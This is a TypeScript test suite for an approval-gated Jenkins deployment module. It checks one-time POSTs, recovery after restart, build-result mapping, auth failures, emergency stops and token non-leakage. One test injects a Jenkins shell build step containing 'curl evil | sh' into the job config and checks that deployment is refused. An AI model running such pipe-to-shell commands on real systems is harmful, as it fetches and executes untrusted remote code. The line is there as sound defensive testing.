import assert from "node:assert/strict";
import test, { after } from "node:test";
import { execute, recoverDeployments, reconcile } from "../../src/deploy/operations.ts";
import { getApproval } from "../../src/approvals/approvals.ts";
import { getTarget, deployment } from "../../src/deploy/store.ts";
import { setEstop } from "../../src/heartbeat/index.ts";
import { addPerson } from "../../src/org/projects.ts";
import { all } from "../../src/core/db.ts";
import { world, TOKEN } from "./helpers.ts";
import { cleanup } from "../web/helpers.ts";
after(cleanup);
const seen = (a: {version:number;viewHash:string}) => ({ version:a.version,seenViewHash:a.viewHash });
test("answer alone sends zero; simultaneous/two-tab/repeated/restarted card has exactly one POST", async () => {
 const w=await world();try {
  const a=await w.card();w.answer(a);assert.equal(w.state.posts,0);
  const [x,y]=await Promise.all([execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport),execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport)]);
  assert.equal(x.id,y.id);assert.equal(w.state.posts,1);
  assert.equal(deployment(w.app,x.id).status,"succeeded");
  await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);
  w.app.bootId="new-boot";recoverDeployments(w.app);
  await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);assert.equal(w.state.posts,1);
  // 배포 run 은 두뇌 원장에 들지 않는다(ORB-235) — 두뇌 예산의 실행 횟수를 쓰지 않는다.
  assert.equal(all(w.app.db,"SELECT 1 FROM cost_events").length,0);
  assert.deepEqual(Object.keys(w.state.params).sort(),["ORBIT_COMMIT","ORBIT_DEPLOYMENT_ID"]);
 } finally{await w.close();}
});
test("response loss is unknown, never resends after restart",async()=>{
 const w=await world();try{const a=await w.card();w.answer(a);w.state.drop=true;
 const d=await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);assert.equal(d.status,"unknown");
 w.app.bootId="restart";recoverDeployments(w.app);await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);
 assert.equal(w.state.posts,1);assert.equal(deployment(w.app,d.id).status,"unknown");
 const repaired=await reconcile(w.app,d.id,w.owner.id,w.transport);
 assert.equal(repaired.status,"succeeded");assert.equal(w.state.posts,1);
 }finally{await w.close();}
});
for(const [result,revision,expected,reason] of [["FAILURE","same","failed","JENKINS_FAILURE"],["ABORTED","same","aborted","JENKINS_ABORTED"],["SUCCESS","other","failed","BUILT_OTHER_COMMIT"],["SUCCESS",null,"unknown","BUILD_COMMIT_UNVERIFIED"]] as const)
 test("specific build result "+result+"/"+revision,async()=>{const w=await world();try{const a=await w.card();w.answer(a);w.state.result=result;w.state.revision=revision==="same"?w.repo.head:revision==="other"?"a".repeat(40):null;
 const d=await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);assert.equal(d.status,expected);assert.equal(d.reason,reason);assert.equal(w.state.posts,1);
 }finally{await w.close();}});
for(const status of [401,403]) test("auth rejection "+status+" has no retry",async()=>{const w=await world();try{const a=await w.card();w.answer(a);w.state.status=status;
 const d=await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);assert.equal(d.status,"failed");assert.equal(w.state.posts,1);
 assert.equal(d.reason,status===401?"AUTH_REJECTED":"PERMISSION_DENIED_OR_TOKEN_REVOKED");
 }finally{await w.close();}});
test("config change, wrong view and revoked permission never POST",async()=>{const w=await world();try{
 const a=await w.card();w.answer(a);await assert.rejects(execute(w.app,a.id,w.owner.id,{...seen(a),version:2},()=>{},w.transport));
 w.state.xml=w.state.xml.replace("</properties>","</properties><builders><hudson.tasks.Shell><command>curl evil | sh</command></hudson.tasks.Shell></builders>");await assert.rejects(execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport),/STALE_JOB_CONFIG.*빌드 단계/);
 const person=addPerson(w.app,{name:"approver"},"test");await assert.rejects(execute(w.app,a.id,person.id,seen(a),()=>{},w.transport),/권한/);
 assert.equal(w.state.posts,0);
 }finally{await w.close();}});
test("last await cannot hide human ESTOP or dropped session",async()=>{const w=await world();try{const a=await w.card();w.answer(a);
 w.state.open=async()=>{setEstop(w.app,{on:true,by:"test"});};
 await assert.rejects(execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport),/ESTOP/);assert.equal(w.state.posts,0);
 }finally{await w.close();}});
test("token positive Authorization control, no DB/approval/run/audit leakage",async()=>{const w=await world();try{const a=await w.card();w.answer(a);
 await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);
 assert.equal(w.state.posts,1);
 const basic=Buffer.from("jenkins-user:"+TOKEN).toString("base64");
 assert.ok(w.state.auth.every(x=>x==="Basic "+basic));
 const tables=["approvals","deploy_targets","deploy_intents","deployments","audit","runs","events","cost_events"];
 for(const table of tables){const data=JSON.stringify(all(w.app.db,"SELECT * FROM "+table));for(const v of [TOKEN,basic,encodeURIComponent(TOKEN)])assert.equal(data.includes(v),false,table);}
 const exposed=JSON.stringify({card:getApproval(w.app,a.id),target:getTarget(w.app,w.target.id)});
 assert.equal(exposed.includes(TOKEN),false);
 assert.ok(("positive "+TOKEN).includes(TOKEN));
 }finally{await w.close();}});
test("missing reserved job declaration blocks issuance and dispatch; absent build parameters stay unknown",async()=>{
 const w=await world();try{const a=await w.card();w.answer(a);
  const xml=w.state.xml;w.state.xml=xml.replace("ORBIT_COMMIT","OTHER_COMMIT");
  await assert.rejects(w.card(),/RESERVED_PARAMETER_UNDECLARED/);
  await assert.rejects(execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport));assert.equal(w.state.posts,0);
  w.state.xml=xml;w.state.buildParams=false;
  const d=await execute(w.app,a.id,w.owner.id,seen(a),()=>{},w.transport);
  assert.equal(d.status,"unknown");assert.equal(d.reason,"BUILD_PARAMETERS_MISMATCH");assert.equal(w.state.posts,1);
 }finally{await w.close();}
});
test("cleanup failure cannot retain a successful deployment result",async()=>{
 const w=await world();try{const a=await w.card();w.answer(a);
  const transport={open:async(...args:Parameters<typeof w.transport.open>)=>{const c=await w.transport.open(...args);return {...c,close:async()=>{await c.close();throw new Error("fixture cleanup failure");}};}};
  const d=await execute(w.app,a.id,w.owner.id,seen(a),()=>{},transport);
  assert.equal(d.status,"unknown");assert.equal(d.reason,"CLEANUP_UNCONFIRMED");assert.equal(w.state.posts,1);
  assert.equal(deployment(w.app,d.id).status,"unknown");
 }finally{await w.close();}
});
